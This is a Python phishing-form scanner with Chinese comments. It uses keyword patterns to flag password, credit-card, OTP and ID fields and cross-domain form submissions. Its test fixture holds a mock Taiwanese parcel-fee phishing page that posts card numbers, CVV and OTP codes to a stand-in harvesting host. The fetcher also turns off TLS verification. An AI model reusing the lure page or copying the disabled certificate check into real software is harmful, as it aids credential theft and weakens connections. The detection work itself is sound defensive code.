import re
from typing import Optional
from urllib.parse import urljoin, urlparse

import httpx
import tldextract
from bs4 import BeautifulSoup

from backend.schemas import FormScanResult
from backend.tools.domain_tracer import _check_ssrf_blocked

# 密碼欄位關鍵字
PASSWORD_KEYWORDS = re.compile(
    r"(password|passwd|passcode|pwd|密碼|登入密碼|網銀密碼)", re.IGNORECASE
)

# 金融／信用卡／OTP／身分證等高敏感個資關鍵字
FINANCIAL_SENSITIVE_KEYWORDS = re.compile(
    r"("
    r"credit.?card|card.?num|cc.?num|ccnumber|cardnumber|cvv|cvc|cvn|csc|"
    r"expir|exp.?date|card.?holder|otp|one.?time|sms.?code|verify.?code|"
    r"bank.?account|routing.?num|iban|swift|ssn|national.?id|id.?card|"
    r"信用卡|卡號|安全碼|背面末三碼|有效期限|到期日|持卡人|"
    r"驗證碼|動態密碼|簡訊碼|一次密碼|銀行帳號|帳戶號碼|身分證|身份證|網銀代號"
    r")",
    re.IGNORECASE,
)


def _get_registered_domain(url: str) -> str:
    ext = tldextract.extract(url)
    if ext.top_domain_under_public_suffix:
        return ext.top_domain_under_public_suffix.lower()
    return (urlparse(url).hostname or "").lower()


def _collect_input_descriptor(tag, soup: BeautifulSoup) -> str:
    """組合 input 的 name、id、placeholder、autocomplete 與對應 label 文字供語意比對。"""
    parts: list[str] = []
    for attr in ("name", "id", "placeholder", "autocomplete", "aria-label"):
        val = tag.get(attr)
        if isinstance(val, list):
            parts.extend(str(v) for v in val)
        elif val:
            parts.append(str(val))

    input_id = tag.get("id")
    if input_id:
        label = soup.find("label", attrs={"for": input_id})
        if label:
            parts.append(label.get_text(" ", strip=True))

    parent_label = tag.find_parent("label")
    if parent_label:
        parts.append(parent_label.get_text(" ", strip=True))

    return " ".join(parts)


def scan_forms(
    url: str,
    html_content: Optional[str] = None,
    timeout: float = 8.0,
    allow_private: bool = False,
) -> FormScanResult:
    """
    手法 4：敏感表單與跨域外傳掃描工具。
    解析頁面中的表單數量、密碼／信用卡／OTP／身分證欄位，並比對 action 是否指向外部網域。
    """
    target_url = url.strip()
    if "://" not in target_url:
        target_url = f"https://{target_url}"

    parsed_base = urlparse(target_url)
    base_host = parsed_base.hostname or ""
    if not base_host:
        return FormScanResult(error=f"無法解析有效的目標網址: {url}")

    # 若未直接傳入 HTML 快照，則先做反 SSRF 檢查再抓取網頁原始碼
    if html_content is None:
        blocked, block_reason = _check_ssrf_blocked(base_host, allow_private=allow_private)
        if blocked:
            return FormScanResult(
                suspicious_signals=[block_reason or "SSRF 防護攔截"],
                error=block_reason,
            )

        headers = {
            "User-Agent": (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
            )
        }
        try:
            with httpx.Client(follow_redirects=True, timeout=timeout, verify=False) as client:
                resp = client.get(target_url, headers=headers)
                html_content = resp.text
                target_url = str(resp.url)
        except httpx.TimeoutException:
            return FormScanResult(error=f"網頁抓取逾時（超過 {timeout} 秒）")
        except Exception as e:
            return FormScanResult(error=f"網頁抓取失敗: {e}")

    soup = BeautifulSoup(html_content, "html.parser")
    forms = soup.find_all("form")
    all_inputs = soup.find_all(["input", "select", "textarea"])

    page_reg_domain = _get_registered_domain(target_url)
    has_password = False
    has_financial = False
    external_domains: list[str] = []
    signals: list[str] = []

    # 1. 檢查所有輸入欄位（包含未使用 <form> 包裹、改用 JS fetch 送出的現代釣魚頁）
    matched_financial_samples: list[str] = []
    for inp in all_inputs:
        input_type = str(inp.get("type", "text")).lower()
        if input_type in {"hidden", "submit", "button", "image", "reset"}:
            continue

        descriptor = _collect_input_descriptor(inp, soup)

        if input_type == "password" or PASSWORD_KEYWORDS.search(descriptor):
            has_password = True

        fin_match = FINANCIAL_SENSITIVE_KEYWORDS.search(descriptor)
        if fin_match:
            has_financial = True
            kw = fin_match.group(0)
            if kw not in matched_financial_samples:
                matched_financial_samples.append(kw)

    # 2. 檢查每個 <form> 的 action 提交目標
    for form in forms:
        raw_action = str(form.get("action", "")).strip()
        if not raw_action or raw_action.startswith(("#", "javascript:")):
            continue

        if raw_action.lower().startswith("mailto:"):
            signals.append(f"異常表單提交方式：直接透過 mailto 將資料寄出 ({raw_action[:40]})")
            continue

        resolved_action = urljoin(target_url, raw_action)
        action_parsed = urlparse(resolved_action)
        if action_parsed.scheme in {"http", "https"} and action_parsed.hostname:
            action_reg_domain = _get_registered_domain(resolved_action)
            if (
                page_reg_domain
                and action_reg_domain
                and action_reg_domain != page_reg_domain
            ):
                if action_reg_domain not in external_domains:
                    external_domains.append(action_reg_domain)

    # 3. 彙整高風險行為訊號
    if has_password:
        signals.append("網頁包含帳號密碼輸入欄位")
    if has_financial:
        sample_str = "、".join(matched_financial_samples[:5])
        signals.append(f"網頁要求高敏感金融或身分資料（偵測關鍵字：{sample_str}）")
    if external_domains:
        signals.append(
            f"高風險跨域外傳：表單資料將提交至外部網域 ({', '.join(external_domains)})"
        )
    if target_url.startswith("http://") and (has_password or has_financial):
        signals.append("嚴重傳輸風險：網頁未加密（明文 HTTP）卻要求輸入密碼或敏感金融資料")
    if len(forms) == 0 and (has_password or has_financial):
        signals.append("無 <form> 標籤但包含敏感輸入框（疑似透過 JavaScript 背景外傳資料）")

    return FormScanResult(
        form_count=len(forms),
        has_password_field=has_password,
        has_sensitive_financial_field=has_financial,
        external_action_domains=external_domains,
        suspicious_signals=signals,
        error=None,
    )


if __name__ == "__main__":
    import json

    # 測試 1：高仿真台灣物流／金融釣魚 HTML 快照（離線精準驗證）
    mock_phishing_html = """
    <html>
      <body>
        <h2>中華郵政包裹異常補繳運費通知</h2>
        <form action="https://data-harvester-gate.xyz/collect.php" method="POST">
          <label for="uid">身分證字號</label>
          <input id="uid" name="id_number" type="text" placeholder="請輸入身分證字號" />
          <label for="cc">信用卡號</label>
          <input id="cc" name="cardnumber" type="text" placeholder="請輸入16碼信用卡號" />
          <input name="cvv" type="password" placeholder="背面安全碼 CVV" />
          <input name="sms_otp" type="text" placeholder="請輸入簡訊驗證碼 OTP" />
          <button type="submit">確認付款</button>
        </form>
      </body>
    </html>
    """

    print("=" * 20, "測試 1：模擬一頁式信用卡＋OTP＋跨域外傳釣魚頁", "=" * 20)
    res1 = scan_forms("https://post-tw-delivery.top/pay", html_content=mock_phishing_html)
    print(json.dumps(res1.model_dump(), indent=2, ensure_ascii=False))

    print("\n", "=" * 20, "測試 2：正常公開網站 (https://www.google.com)", "=" * 20)
    res2 = scan_forms("https://www.google.com")
    print(json.dumps(res2.model_dump(), indent=2, ensure_ascii=False))